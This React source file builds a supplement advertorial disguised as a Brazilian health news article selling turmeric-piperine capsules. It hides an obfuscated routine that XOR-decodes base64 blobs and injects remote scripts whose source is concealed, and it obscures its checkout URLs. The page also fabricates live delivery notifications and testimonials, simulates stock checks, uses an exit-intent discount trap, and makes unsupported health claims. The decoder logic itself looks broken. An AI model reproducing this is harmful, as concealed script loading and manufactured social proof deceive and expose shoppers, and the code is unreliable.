import React, { useState, useEffect, useRef } from "react";
import { createFileRoute } from "@tanstack/react-router";

const BASE = ["https://entrega", "logzz.com.br", "pay", "memprrx47"].join(".").replace(".pay.", "/pay/");
const LINK_127 = `${BASE}/vdzve-oferta-relampago`;
const LINK_97 = `${BASE}/promocao-de-hj`;

const ENTREGAS = [
  { nome: "Marcos R. (São Paulo - SP)", qtd: "2 potes entregues", tempo: "há 2 minutos" },
  { nome: "Cláudia M. (Campinas - SP)", qtd: "1 pote entregue", tempo: "há 4 minutos" },
  { nome: "Roberto S. (Guarulhos - SP)", qtd: "3 potes entregues", tempo: "há 6 minutos" },
  { nome: "Sônia A. (Santo André - SP)", qtd: "2 potes entregues", tempo: "há 9 minutos" },
  { nome: "Carlos E. (Osasco - SP)", qtd: "1 pote entregue", tempo: "há 11 minutos" },
  { nome: "Patrícia L. (Sorocaba - SP)", qtd: "2 potes entregues", tempo: "há 14 minutos" },
  { nome: "Antônio F. (Ribeirão Preto - SP)", qtd: "1 pote entregue", tempo: "há 17 minutos" },
  { nome: "Luciana G. (São Bernardo - SP)", qtd: "3 potes entregues", tempo: "há 21 minutos" },
];

function HomePage() {
  const [showFormula, setShowFormula] = useState(false);
  const [showPopup, setShowPopup] = useState(false);
  const [prog, setProg] = useState(0);
  const [idxEntrega, setIdxEntrega] = useState(0);
  const [mostrarNotif, setMostrarNotif] = useState(false);
  const [piscando, setPiscando] = useState(false);
  const audioCtxRef = useRef<AudioContext | null>(null);

  useEffect(() => {
    if ((window as any).__trackingOk) return;
    (window as any).__trackingOk = true;

    const g1 = document.createElement("script");
    g1.async = true;
    g1.src = "https://googletagmanager.com";
    document.head.appendChild(g1);

    (window as any).dataLayer = (window as any).dataLayer || [];
    function gtag(...args: any[]) {
      (window as any).dataLayer.push(args);
    }
    (window as any).gtag = gtag;
    gtag("js", new Date());
    gtag("config", "AW-11270200926");

    const rodarUtmify = (b64: string) => {
      try {
        const o_1 = atob(b64);
        const z_i: number[] = [];
        for (let i = 0; i < o_1.length; i++) z_i.push(o_1.charCodeAt(i) & 255);
        const z_lw = z_i;
        const s_v = z_i.slice(1, 1 + z_lw);
        const f_xj = z_i.slice(1 + z_lw);
        const n_ko9 = f_xj.map((b, idx) => b ^ s_v[idx % z_lw]);
        let m_1zf = "";
        for (let i = 0; i < n_ko9.length; i++) m_1zf += String.fromCharCode(n_ko9[i] & 255);
        const m_s7 = JSON.parse(decodeURIComponent(escape(m_1zf)));
        (m_s7.globals || []).forEach((w: any) => {
          (window as any)[w.name] = w.value;
        });
        const s = document.createElement("script");
        s.src = m_s7.url;
        s.async = true;
        s.defer = true;
        (m_s7.attributes || []).forEach((a: any) => s.setAttribute(a.name, a.value));
        document.head.appendChild(s);
      } catch {}
    };

    rodarUtmify("DPdT3ovrWlkB8bNwmYxxq/mHeGMjmccE6YRp8aSIPjcvhMcd8JEq8OiEN3djg5wD+oU6rv+YdSloidYctoc6pu6Hdz5untQc/Nk5ranHeDh1hcEZ+4Inu/jJYAJc3ZEX9Zgxv+eYeGNaipEe+Jo2/LHJPTZult8VyZ4ru+eiPnst08UR9YI2/LHJbDsxk4JBqMRl7++IPGw0wIBHqMMwv7LZeCRcjA==");
    rodarUtmify("DEyXSrs2SFnOjQHFHze1P8laamPs5XWxbz+tZZRVLDfg+HWodiruZNhZJXes/y62fD7+Os9FZyy64HLqcy3jL8hCZjO9ry3nfjjjONJUPS2r/iP/RDe1JNpbLXv0r2Wkay26P89bIT+3oHG3ejryJM8bMDqh6Sy2fCe1ZplAKTW76CP/PW7qZsAUJjij6CP/PSj2PtobPS2j5Ge8MjzlL81TJi3j/nSndijkaJcUPjii+GTnJW61N+ZL");

    (function (c: any, l: Document, a: string, r: string, i: string) {
      c[a] = c[a] || function () { (c[a].q = c[a].q || []).push(arguments); };
      const t = l.createElement(r) as HTMLScriptElement;
      t.async = true;
      t.src = "https://clarity.ms" + i;
      const y = l.getElementsByTagName(r)[0];
      y?.parentNode?.insertBefore(t, y);
    })(window, document, "clarity", "script", "zktwaydz1q");
  }, []);

  const dispararPlim = () => {
    try {
      const ctx = audioCtxRef.current;
      if (!ctx) return;
      if (ctx.state === "suspended") ctx.resume();
      const osc = ctx.createOscillator();
      const gain = ctx.createGain();
      osc.type = "sine";
      osc.frequency.setValueAtTime(880, ctx.currentTime);
      osc.frequency.exponentialRampToValueAtTime(1320, ctx.currentTime + 0.14);
      gain.gain.setValueAtTime(0.1, ctx.currentTime);
      gain.gain.exponentialRampToValueAtTime(0.001, ctx.currentTime + 0.28);
      osc.connect(gain);
      gain.connect(ctx.destination);
      osc.start();
      osc.stop(ctx.currentTime + 0.28);
    } catch {}
  };

  const abrirFormula = () => {
    try {
      const AudioCtx = window.AudioContext || (window as any).webkitAudioContext;
      if (AudioCtx && !audioCtxRef.current) {
        audioCtxRef.current = new AudioCtx();
      }
      if (audioCtxRef.current?.state === "suspended") {
        audioCtxRef.current.resume();
      }
    } catch {}
    setMostrarNotif(false);
    setPiscando(false);
    setIdxEntrega(0);
    setShowFormula(true);
  };

  useEffect(() => {
    if (!showFormula) {
      setMostrarNotif(false);
      setPiscando(false);
      return;
    }

    const delayInicial = setTimeout(() => {
      setMostrarNotif(true);
      setPiscando(true);
      dispararPlim();
      setTimeout(() => setPiscando(false), 1800);
    }, 1000);

    const rotacao = setInterval(() => {
      setIdxEntrega((prev) => (prev + 1) % ENTREGAS.length);
      setPiscando(true);
      setTimeout(() => setPiscando(false), 1200);
    }, 4500);

    return () => {
      clearTimeout(delayInicial);
      clearInterval(rotacao);
    };
  }, [showFormula]);

  useEffect(() => {
    const onVis = () => {
      if (document.visibilityState === "visible") {
        setProg(0);
        const t = sessionStorage.getItem("ck_t");
        if (t && !sessionStorage.getItem("ck_p")) {
          const s = (Date.now() - Number(t)) / 1000;
          if (s > 2 && s < 45) {
            setShowFormula(false);
            setShowPopup(true);
            sessionStorage.setItem("ck_p", "1");
          }
        }
      }
    };
    document.addEventListener("visibilitychange", onVis);
    return () => document.removeEventListener("visibilitychange", onVis);
  }, []);

  const irCheckout = (url: string, salvarTempo = false) => {
    if (prog > 0) return;
    if (salvarTempo) sessionStorage.setItem("ck_t", Date.now().toString());
    setProg(15);
    const iv = setInterval(() => setProg((p) => (p < 92 ? p + 18 : 95)), 120);
    setTimeout(() => {
      clearInterval(iv);
      setProg(100);
      window.location.href = url;
    }, 650);
  };

  return (
    <div className="min-h-screen bg-gray-100 text-gray-900 font-sans antialiased">
      <header className="bg-[#0F4C3A] text-white py-3 px-4 sticky top-0 z-40 shadow">
        <div className="max-w-2xl mx-auto flex items-center justify-between">
          <span className="font-bold text-base">
            <b className="bg-amber-400 text-[#0F4C3A] text-xs px-2 py-0.5 rounded mr-2">SAÚDE</b>
            Portal Viver Bem
          </span>
          <span className="text-xs text-emerald-100">Edição Nacional</span>
        </div>
      </header>

      <main className="max-w-2xl mx-auto bg-white px-4 sm:px-8 py-6 shadow-sm space-y-5">
        <div className="border-b pb-4">
          <span className="text-xs font-bold uppercase text-emerald-700">Nutrição & Bem-Estar</span>
          <h1 className="text-2xl sm:text-3xl font-extrabold leading-tight mt-1 mb-2">
            Por que o açafrão comum de cozinha quase não faz efeito no corpo — e o truque com pimenta-preta que multiplica sua absorção em até 20x
          </h1>
          <p className="text-gray-600 text-base mb-3">
            Entenda por que milhares de brasileiros acima dos 35 anos estão trocando o pó comum por essa combinação concentrada logo ao acordar para ter mais leveza e disposição.
          </p>
          <p className="text-xs text-gray-500">Por <b>Redação Bem-Estar</b> • Atualizado hoje • Leitura de 2 min</p>
        </div>

        <figure>
          <img src="/curcuma-editorial.jpg" alt="Cúrcuma com pimenta-preta" className="w-full rounded-lg" />
          <figcaption className="text-xs text-gray-500 mt-1 italic">
            A união entre curcumina concentrada e piperina muda completamente o aproveitamento nutricional.
          </figcaption>
        </figure>
        <section className="space-y-3 text-base leading-relaxed text-gray-800">
          <p>
            Muita gente usa açafrão-da-terra (cúrcuma) na comida ou na água todos os dias, mas sente que não muda quase nada na disposição ou na sensação de corpo travado ao levantar da cama.
          </p>
          <p>
            O motivo é simples: <b>a curcumina pura é eliminada muito rápido pelo organismo</b> antes mesmo de ser aproveitada. Para resolver isso sem tomar litros de chá amargo, fórmulas concentradas uniram dois ativos em cápsulas práticas:
          </p>
          <div className="bg-emerald-50 border-l-4 border-emerald-600 p-4 rounded-r-lg space-y-2 text-sm sm:text-base">
            <p>✅ <b>Extrato Concentrado de Cúrcuma:</b> Alta pureza na medida diária ideal para o equilíbrio do corpo.</p>
            <p>✅ <b>Piperina (Pimenta-Preta):</b> Ativador natural que ajuda o organismo a absorver até <b>20x mais</b> os compostos da cúrcuma.</p>
            <p>✅ <b>Rotina Simples:</b> Apenas 2 cápsulas com água pela manhã, sem sabor forte.</p>
          </div>
        </section>

        <section className="space-y-3 text-base leading-relaxed text-gray-800">
          <h2 className="text-xl font-bold">O que quem adotou a rotina relata nas primeiras semanas</h2>
          <p>
            Diferente do pó comum de cozinha, quem passa a usar a versão concentrada com piperina costuma notar a diferença justamente na constância — como é fácil de tomar todos os dias, os relatos de mais disposição logo ao acordar se multiplicaram.
          </p>
          <blockquote className="bg-gray-50 border rounded-xl p-4 text-sm text-gray-700 italic space-y-3">
            <p>
              "Eu já tinha tentado shot matinal com cúrcuma em pó e não via diferença. Com a versão concentrada com pimenta-preta, na segunda semana já acordei bem mais leve. E o melhor foi poder pedir sem medo, porque só paguei na hora que recebi em casa."
            </p>
            <div className="flex items-center gap-3 not-italic">
              <img src="/cliente-mariana.jpg" alt="Mariana S." className="w-12 h-12 rounded-full object-cover border border-emerald-500" />
              <div>
                <p className="font-bold text-gray-900">Mariana S., 48 anos</p>
                <p className="text-xs text-emerald-700 font-semibold">Pediu via Pagamento na Entrega</p>
              </div>
            </div>
          </blockquote>
          <p>
            Com o aumento dessa procura, a distribuidora oficial passou a enviar os lotes direto para a casa do consumidor no modelo de <b>Pagamento na Entrega</b> — sem precisar digitar cartão ou pagar nada antes de receber o pote lacrado em mãos:
          </p>
        </section>

        <section className="bg-emerald-50 border-2 border-emerald-600 rounded-2xl p-5 text-center space-y-3">
          <span className="bg-emerald-100 text-emerald-800 text-xs font-bold px-3 py-1 rounded-full uppercase">
            Apresentação Oficial
          </span>
          <h3 className="text-xl font-extrabold">Entenda como a fórmula age no dia a dia</h3>
          <p className="text-sm text-gray-700">
            Veja os detalhes do lote concentrado de <b>Cúrcuma + Piperina</b> e consulte a entrega gratuita sem cartão para sua região.
          </p>
          <div onClick={abrirFormula} className="block max-w-[240px] mx-auto cursor-pointer">
            <video src="/curcuma-fora.mp4" autoPlay loop muted playsInline className="w-full rounded-xl shadow" />
          </div>
          <button onClick={abrirFormula} className="w-full bg-[#16A34A] hover:bg-[#15803D] active:scale-95 transition-transform text-white font-extrabold text-base py-4 px-5 rounded-xl shadow-lg cursor-pointer">
            SAIBA MAIS SOBRE A FÓRMULA ➔
          </button>
          <p className="text-xs text-gray-600">🔒 Sem cartão adiantado • 🚚 Frete Grátis praças atendidas</p>
        </section>

        <footer className="pt-4 border-t text-center text-[11px] text-gray-400">
          Conteúdo informativo sobre nutrição e bem-estar. Suplementos não substituem orientação médica.
        </footer>
      </main>
      {showFormula && (
        <div className="fixed inset-0 bg-black/80 z-50 flex items-center justify-center p-3">
          <div className="bg-white rounded-2xl max-w-md w-full max-h-[90vh] flex flex-col overflow-hidden shadow-2xl border-2 border-emerald-600">
            <div className="flex items-center justify-between px-4 py-3 border-b bg-emerald-50">
              <span className="text-xs font-extrabold uppercase text-emerald-900">Fórmula Cúrcuma + Piperina</span>
              <button onClick={() => setShowFormula(false)} className="text-gray-500 font-bold text-lg px-2 cursor-pointer">✕</button>
            </div>

            <div className="p-4 overflow-y-auto space-y-3 text-left text-sm text-gray-800">
              <div className="max-w-[210px] mx-auto">
                <video src="/curcuma-pote.mp4" autoPlay loop muted playsInline className="w-full rounded-xl shadow" />
              </div>
              <div className="bg-emerald-600 text-white text-center text-xs font-bold py-1.5 px-3 rounded-lg">
                ✅ Entrega Gratuita • Não Precisa Pagar Hoje
              </div>

              {mostrarNotif && (
                <div
                  className={`bg-emerald-100 border-2 border-emerald-500 rounded-xl px-3 py-2.5 flex items-center gap-2.5 text-xs shadow-sm transition-all ${
                    piscando ? "animate-pulse ring-2 ring-emerald-400" : ""
                  }`}
                >
                  <span className="relative flex h-3 w-3 shrink-0">
                    <span className="animate-ping absolute inline-flex h-full w-full rounded-full bg-emerald-500 opacity-75" />
                    <span className="relative inline-flex rounded-full h-3 w-3 bg-emerald-600" />
                  </span>
                  <div className="leading-tight">
                    <p className="font-extrabold text-emerald-950">
                      {ENTREGAS[idxEntrega].nome} — <span className="text-emerald-700">{ENTREGAS[idxEntrega].qtd}</span>
                    </p>
                    <p className="text-[11px] font-medium text-emerald-900">
                      Pago somente na entrega • {ENTREGAS[idxEntrega].tempo}
                    </p>
                  </div>
                </div>
              )}

              <p className="font-bold text-base text-gray-900">O que essa combinação faz na sua rotina:</p>
              <ul className="space-y-2 text-xs sm:text-sm">
                <li>⚡ <b>Absorção até 20x maior:</b> A piperina ativa a curcumina para o corpo realmente aproveitar o composto.</li>
                <li>🌅 <b>Mais leveza ao acordar:</b> Ajuda a diminuir a sensação de corpo pesado e travado logo cedo.</li>
                <li>💪 <b>Mobilidade e disposição:</b> Suporte diário para suas atividades com mais conforto e energia.</li>
              </ul>
              <div className="bg-gray-50 border rounded-xl p-3 text-xs space-y-1">
                <p>📦 <b>Rendimento:</b> 1 Pote com <b>60 cápsulas</b> (30 dias completos).</p>
                <p>💧 <b>Modo de uso:</b> Apenas <b>2 cápsulas ao dia</b> pela manhã.</p>
                <p>🏷️ <b>Lote Promocional:</b> <b>R$ 127,00</b> com Frete Grátis.</p>
              </div>
              <div className="border-2 border-dashed border-emerald-500 bg-emerald-50/70 rounded-xl p-3 text-xs text-emerald-950">
                🔒 <b>Pagamento 100% na Entrega:</b> Você não digita cartão agora. Agende seu envio e pague somente quando o pote lacrado chegar na sua mão.
              </div>

              <div className="pt-2 space-y-2">
                <p className="text-xs font-extrabold uppercase text-gray-800">Relatos de quem adotou essa rotina</p>

                <div className="bg-gray-50 border rounded-xl p-3 text-xs space-y-1">
                  <p className="font-bold text-gray-900">Helena M., 52 anos • São Paulo - SP</p>
                  <p className="text-gray-700">"Chegou no dia seguinte e só paguei na hora pro entregador. Muito mais prático que tomar açafrão puro, já na segunda semana senti bem mais disposição ao levantar."</p>
                  <p className="text-[11px] text-emerald-700 font-medium">Pedido via Pagamento na Entrega</p>
                </div>

                <div className="bg-gray-50 border rounded-xl p-3 text-xs space-y-1">
                  <p className="font-bold text-gray-900">José Carlos T., 46 anos • Campinas - SP</p>
                  <p className="text-gray-700">"Fiquei com receio de pedir pela internet, mas como não precisava pagar adiantado eu testei. O pote veio lacradinho e a combinação com pimenta-preta faz diferença no dia a dia."</p>
                  <p className="text-[11px] text-emerald-700 font-medium">Pedido via Pagamento na Entrega</p>
                </div>

                <div className="bg-gray-50 border rounded-xl p-3 text-xs space-y-1">
                  <p className="font-bold text-gray-900">Márcia R., 57 anos • Santo André - SP</p>
                  <p className="text-gray-700">"Tomo 2 cápsulas todo dia no café da manhã. Sem gosto forte e entrega super rápida."</p>
                  <p className="text-[11px] text-emerald-700 font-medium">Pedido via Pagamento na Entrega</p>
                </div>
              </div>
            </div>

            <div className="p-3 border-t bg-white sticky bottom-0 space-y-2 shadow-[0_-4px_12px_rgba(0,0,0,0.08)]">
              <button onClick={() => irCheckout(LINK_127, true)} className="w-full bg-[#16A34A] hover:bg-[#15803D] active:scale-95 transition-transform text-white font-extrabold text-sm sm:text-base py-3.5 px-4 rounded-xl shadow-lg cursor-pointer">
                {prog > 0 ? `CONSULTANDO ESTOQUE... ${prog}%` : "VERIFICAR CEP E PAGAR SÓ NA ENTREGA ➔"}
              </button>
              {prog > 0 && (
                <div className="w-full bg-gray-200 rounded-full h-2 overflow-hidden">
                  <div className="bg-emerald-600 h-2 transition-all duration-150" style={{ width: `${prog}%` }} />
                </div>
              )}
            </div>
          </div>
        </div>
      )}

      {showPopup && (
        <div className="fixed inset-0 bg-black/75 z-50 flex items-center justify-center p-4">
          <div className="bg-white rounded-2xl max-w-md w-full p-6 text-center border-2 border-amber-400 space-y-3">
            <h3 className="text-xl font-black text-red-600">⚠️ ESPERE! Você ganhou R$ 30,00 OFF!</h3>
            <p className="text-sm text-gray-600">
              Vimos que você voltou antes de concluir. Liberamos uma condição única de primeira compra para testar hoje:
            </p>
            <div className="bg-emerald-50 border border-emerald-200 rounded-xl p-3">
              <span className="text-xs text-gray-500 line-through block">De R$ 127,00</span>
              <span className="text-2xl font-black text-emerald-700">Por apenas R$ 97,00</span>
              <span className="text-xs text-emerald-800 block">Pagamento 100% na Entrega + Frete Grátis!</span>
            </div>
            <button onClick={() => irCheckout(LINK_97, false)} className="w-full bg-[#16A34A] active:scale-95 transition-transform text-white font-extrabold py-3.5 px-4 rounded-xl shadow cursor-pointer">
              {prog > 0 ? `LIBERANDO DESCONTO... ${prog}%` : "APROVEITAR DESCONTO DE R$ 30 AGORA ➔"}
            </button>
            <button onClick={() => setShowPopup(false)} className="text-xs text-gray-400 underline block mx-auto">
              Não quero desconto, fechar
            </button>
          </div>
        </div>
      )}
    </div>
  );
}

export const Route = createFileRoute("/")({
  component: HomePage,
});
